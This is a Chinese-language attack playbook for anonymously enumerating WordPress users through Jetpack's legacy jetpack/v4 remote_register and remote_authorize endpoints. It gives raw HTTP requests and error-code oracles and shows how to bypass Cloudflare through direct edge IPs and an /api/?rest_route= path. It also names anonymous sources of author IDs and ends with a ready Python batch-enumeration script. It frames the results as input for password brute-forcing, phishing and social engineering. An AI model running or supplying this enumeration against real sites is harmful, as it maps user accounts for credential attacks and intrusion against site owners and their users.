# Jetpack v4 remote_register / remote_authorize 匿名用户存在性枚举

## 原理

Jetpack 老版 REST 端点 `jetpack/v4/remote_register` 与 `jetpack/v4/remote_authorize` 的
permission 回调对匿名请求放行，进入 handler 后才用 body 参数做用户查询。查询分两段：

1. 先把 `local_user`（register）或 `state`（authorize）解析成 WP 用户；
2. 解析成功才进入下一步 secret/nonce 校验。

因此「用户不存在」与「用户存在但后续参数缺失」落在不同错误码上，形成存在性 oracle。
字段接受 user ID / user_login / user_email。

## 前置条件

- 目标为 WordPress，装有 Jetpack，REST 命名空间 `jetpack/v4` 已注册且含上述两个路由。
- 公网可达，无需账号 / Cookie / Token。
- 若目标在 Cloudflare 后：需拿到其 CloudFront 边缘或源站 IP，`--resolve` 直连并保持 SNI/Host 为真实域名，
  且必须 `--noproxy '*'`（否则本机代理会把流量拉回 CF 撞 challenge）。

## 请求与判据

### 0) 匿名可达性基线

```http
POST /wp-json/jetpack/v4/remote_register HTTP/1.1
Host: TARGET
Content-Type: application/json

{}
```

```http
HTTP/1.1 500
{"code":400,"message":"Jetpack: [local_user_missing] The required \"local_user\" parameter is missing."}
```

拿到 `local_user_missing` = 端点匿名可达且确实读取 body 参数（不是前置层拦掉的假响应）。

### 1) register 通道（按 ID / login / email）

```http
POST /wp-json/jetpack/v4/remote_register HTTP/1.1
Host: TARGET
Content-Type: application/json

{"local_user":999999999}
```

```http
HTTP/1.1 500
{"code":400,"message":"Jetpack: [input_error] Valid user is required"}
```

```http
POST /wp-json/jetpack/v4/remote_register HTTP/1.1
Host: TARGET
Content-Type: application/json

{"local_user":<真实ID>}
```

```http
HTTP/1.1 500
{"code":400,"message":"Jetpack: [nonce_missing] The required \"nonce\" parameter is missing."}
```

判据表：

| 回显 | 语义 |
|---|---|
| `local_user_missing` | 没传参数（基线） |
| `input_error` / `Valid user is required` | **用户不存在** |
| `nonce_missing` | **用户存在**，已越过用户校验进入 nonce 校验 |

### 2) authorize 通道（按 state = 用户 ID）

```http
POST /wp-json/jetpack/v4/remote_authorize HTTP/1.1
Host: TARGET
Content-Type: application/json

{"secret":"a","state":<真实ID>,"redirect_uri":"https://TARGET/","code":"b"}
```

```http
HTTP/1.1 500
{"code":400,"message":"Jetpack: [verify_secrets_missing] Verification secrets not found"}
```

```http
POST /wp-json/jetpack/v4/remote_authorize HTTP/1.1
Host: TARGET
Content-Type: application/json

{"secret":"a","state":1,"redirect_uri":"https://TARGET/","code":"b"}
```

```http
HTTP/1.1 500
{"code":404,"message":"Jetpack: [user_unknown] User not found."}
```

两通道结论应一致；不一致时以阳性对照（已知存在的 ID）为准排查缓存/前置层。

### 3) 等价边缘入口

当前置层只放行 `/api/` 时：

```
https://TARGET/api/?rest_route=/jetpack/v4/remote_authorize
```

实测同一 body 返回完全一致的错误码，可作旁路。

## 候选 ID 来源

```
GET /wp-json/ti-api/v1/posts?per_page=100&_fields=id,author
```

匿名可读，`author` 字段即真实 user ID；再对每个 ID 发一次 register/authorize 即可确认并建立
ID → 账号 映射。`/wp-json/wp/v2/users` 未禁用时更直接。

## 批量脚本骨架

```python
import json, sys, time, requests

BASE = "https://TARGET"           # 或边缘 IP + Host 头
S = requests.Session(); S.trust_env = False   # 等价 --noproxy '*'

def exists_register(u):
    r = S.post(f"{BASE}/wp-json/jetpack/v4/remote_register",
               json={"local_user": u}, timeout=15, verify=False)
    m = r.text
    if "nonce_missing" in m:       return True
    if "input_error" in m:         return False
    return None                    # 未知，需人工看

def exists_authorize(uid):
    r = S.post(f"{BASE}/wp-json/jetpack/v4/remote_authorize",
               json={"secret": "a", "state": uid,
                     "redirect_uri": f"{BASE}/", "code": "b"},
               timeout=15, verify=False)
    if "verify_secrets_missing" in r.text: return True
    if "user_unknown" in r.text:           return False
    return None

for cand in sys.argv[1:]:
    v = exists_register(cand)      # 数字/登录名/邮箱均可
    print(cand, v)
    time.sleep(0.5)
```

## 失败排查

1. 返回 HTML 或 `403 cf-mitigated: challenge` → 打到了 Cloudflare，改 `--resolve` 直连边缘 + `--noproxy '*'`。
2. `404 rest_no_route` → 新版 Jetpack 已移除这两个端点，或 jetpack/v4 未启用；先读 `/wp-json/` 索引。
3. 所有请求都是 `local_user_missing` → 漏了 `Content-Type: application/json`，或 CDN 剥了 body。
4. 所有 ID 都 `nonce_missing` → 先用超大 ID 做阴性对照，排除缓存/统一响应。
5. 本手法只给存在性与 ID；secret/nonce 推不出来，连接归属无法匿名改写（同批探测已证否），
   不要再往「匿名劫持 Jetpack 连接」上投入。

## 影响面

匿名可批量判定站点用户（ID、登录名、邮箱）是否存在 → 为口令爆破/钓鱼/社工提供准确账号面，
并可估算用户规模。单条为低危信息泄露，但可与 xmlrpc/jitm 等其它 WP 面串联。
